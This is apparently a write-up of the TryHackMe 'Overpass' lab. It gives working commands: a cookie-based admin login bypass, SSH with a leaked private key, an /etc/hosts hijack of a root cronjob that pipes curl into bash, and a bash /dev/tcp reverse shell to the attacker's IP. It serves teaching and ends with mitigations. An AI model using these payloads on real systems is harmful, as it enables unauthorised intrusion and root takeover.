# TryHackMe: Overpass — Writeup

- **Room:** Overpass
- **Difficulty:** Easy
- **IP:** `10.130.150.78`
- **My IP:** `192.168.136.207`

## 1. Reconnaissance

The room's introduction hints at using **OWASP** tools to discover vulnerabilities, so I focused on web enumeration first.

I started with a Nmap scan against the target:

```bash
nmap -sV -sC -T4 10.130.150.78
```

```
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Golang net/http server (Go-IPFS json-rpc or InfluxDB API)
```

Only two ports are open: SSH and a Go-based web server.

### Content discovery

Using OWASP's dirbuster (as hinted), I discovered a hidden **`/admin`** subdirectory that returns a login page.

The main page also gives access to a list of team members and their roles:


| Name           | Role                                                  |
| -------------- | ----------------------------------------------------- |
| Ninja          | Lead Developer                                        |
| Pars           | Shibe Enthusiast and Emotional Support Animal Manager |
| Szymex         | Head Of Security                                      |
| Bee            | Chief Drinking Water Coordinator                      |
| MuirlandOracle | Cryptography Consultant                               |


## 2. Broken login logic in JavaScript

Inspecting the JavaScript behind the `/admin` login page revealed a flaw: the authentication check is performed **client-side**. If the login request fails, the code only checks whether a cookie named `SessionToken` exists.

I created a cookie `SessionToken` with the value `admin` (for example, from the browser console):

```javascript
document.cookie = "SessionToken=admin";
```

Refreshing `/admin` with this cookie bypasses the login and gives access to an admin page containing:

- A new user: **james**
- His **RSA private key** (passphrase: `james13`)

## 3. SSH access as james

The RSA key must be properly formatted before SSH accepts it:

1. Save the key to a file, e.g. `id_rsa_james`.
2. Restrict the permissions (SSH refuses world-readable keys):

```bash
chmod 600 id_rsa_james
```

Then connect as james:

```bash
ssh -i id_rsa_james james@10.130.150.78
```

User flag:

```
thm{65c1aaf000506e56996*********}
```

## 4. Privilege escalation via cronjob

Looking at james's crontab (`crontab -l`), I found a scheduled job that runs **every minute** and pulls the source code from the **Overpass** host (the company's domain) to rebuild the site:

```
* * * * * curl overpass.thm/downloads/src/buildscript.sh | bash
```

Since the cronjob resolves `overpass.thm` before executing whatever it downloads, I hijacked the domain:

### Step 1 — Redirect the domain on the target

I modified `/etc/hosts` on the target machine (the file is writable by james) so that `overpass.thm` points to **my attacker IP**:

```
192.168.136.207  overpass.thm
```

### Step 2 — Host a malicious buildscript

On my machine, I created the directory structure the cronjob expects:

```bash
mkdir -p downloads/src
cat > downloads/src/buildscript.sh << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/192.168.136.207/8080 0>&1
EOF
```

### Step 3 — Serve the script and catch the shell

From the parent directory of `downloads/`, I started a Python web server on port 80 (the cronjob downloads the script over HTTP):

```bash
python3 -m http.server 80
```

And on another shell, I set up a listener on port 8080:

```bash
nc -lvnp 8080
```

Within a minute, the cronjob fetched my malicious `buildscript.sh` and executed it as root, giving me a **root reverse shell**.

## 5. Conclusion

This room chains two classic weaknesses:

1. **Client-side authentication:** the admin panel trusts a browser cookie, so setting `SessionToken=admin` bypasses the login and leaks james's RSA key.
2. **Insecure cronjob / domain hijack:** a root cronjob executes code fetched over plain HTTP from a domain the attacker can redirect via a writable `/etc/hosts`.

**Mitigations:** enforce authentication server-side, and never pipe remote scripts to bash in cron jobs; pin hosts, verify sources, and protect system files from modification.
